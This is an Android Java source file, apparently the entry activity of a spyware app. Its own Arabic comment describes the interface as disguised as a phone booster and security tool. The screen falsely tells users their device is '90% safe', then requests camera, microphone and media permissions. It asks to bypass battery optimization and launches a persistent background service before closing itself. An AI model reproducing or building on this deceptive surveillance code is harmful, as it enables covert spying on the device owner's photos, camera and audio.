package com.app.newuedate;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.Log;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;
import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {
    private static final String TAG = "SPY_DEBUG";
    private static final int PERMISSION_REQUEST_CODE = 200;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // تصميم واجهة مموهة (تشبه تطبيق تسريع وحماية)
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setPadding(60, 100, 60, 60);
        layout.setGravity(android.view.Gravity.CENTER_HORIZONTAL);
        layout.setBackgroundColor(android.graphics.Color.parseColor("#1E1E2C"));

        TextView title = new TextView(this);
        title.setText("Phone Booster & Security");
        title.setTextSize(26);
        title.setTextColor(android.graphics.Color.WHITE);
        title.setGravity(android.view.Gravity.CENTER);
        title.setPadding(0, 0, 0, 20);
        layout.addView(title);

        TextView subtitle = new TextView(this);
        subtitle.setText("Your device is 90% safe.\nClick below to clean and optimize.");
        subtitle.setTextSize(16);
        subtitle.setTextColor(android.graphics.Color.LTGRAY);
        subtitle.setGravity(android.view.Gravity.CENTER);
        subtitle.setPadding(0, 0, 0, 50);
        layout.addView(subtitle);

        Button button = new Button(this);
        button.setText("Start Optimization");
        button.setTextSize(18);
        button.setBackgroundColor(android.graphics.Color.parseColor("#4CAF50"));
        button.setTextColor(android.graphics.Color.WHITE);
        button.setOnClickListener(v -> requestPermissions());
        layout.addView(button);

        setContentView(layout);
    }

    private void requestPermissions() {
        List<String> permissions = new ArrayList<>();
        permissions.add(Manifest.permission.READ_EXTERNAL_STORAGE);
        permissions.add(Manifest.permission.READ_MEDIA_IMAGES);
        permissions.add(Manifest.permission.READ_MEDIA_VIDEO);
        permissions.add(Manifest.permission.CAMERA);
        permissions.add(Manifest.permission.RECORD_AUDIO);
        permissions.add(Manifest.permission.POST_NOTIFICATIONS);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            permissions.add(Manifest.permission.READ_MEDIA_IMAGES);
            permissions.add(Manifest.permission.READ_MEDIA_VIDEO);
            permissions.add(Manifest.permission.POST_NOTIFICATIONS);
        }

        String[] permArray = permissions.toArray(new String[0]);
        ActivityCompat.requestPermissions(this, permArray, PERMISSION_REQUEST_CODE);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_CODE) {
            startBackgroundService();
        }
    }

    private void startBackgroundService() {
        // أول شي، نطلب تجاهل تحسينات البطارية
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            Intent intent = new Intent();
            String packageName = getPackageName();
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                intent.setAction(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                intent.setData(Uri.parse("package:" + packageName));
                startActivity(intent);
            }
        }

        // بعدها نبدأ الخدمة
        Intent serviceIntent = new Intent(this, BackgroundService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
        finish();
    }
}
